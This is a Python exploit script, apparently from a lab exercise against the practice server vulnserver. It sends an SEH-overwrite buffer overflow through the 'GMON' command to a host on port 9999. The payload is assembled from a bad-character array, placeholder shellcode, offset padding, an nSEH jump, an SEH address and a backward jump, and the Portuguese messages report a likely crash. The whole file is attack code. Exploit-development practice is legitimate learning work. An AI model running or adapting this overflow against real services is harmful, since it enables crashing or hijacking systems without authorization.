import socket
import time

target = "192.168.0.15"
port = 9999

shellcode = b"A" * 1000 
offset = b"B" * 2514
nseh = b"\x90\x90\xEB\x06"
seh = b"\xB4\x10\x50\x62"
nop = b"\x90" * 6
jmpback = b"\xE9\x33\xF2\xFF\xFF"

badchars = b""

for i in range(1, 256):
    badchars += bytes([i])
    
    
crash = b"C" * (6474 - len(shellcode) - len(offset) - len(nseh) - len(seh) - len(nop) - len(jmpback) - len(badchars))  
payload = badchars + shellcode + offset + nseh + seh  + nop + jmpback + crash

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.settimeout(5)
s.connect((target, port))

banner = s.recv(1024)
if not banner:
	print("[!] Sem banner. Serviço pode ter crashado.")

s.send(b"GMON /.:/ " + payload + b"\r\n")
response = s.recv(1024)

if not response:
	print("[!] Sem resposta no GMON. Possível crash.")

s.close()


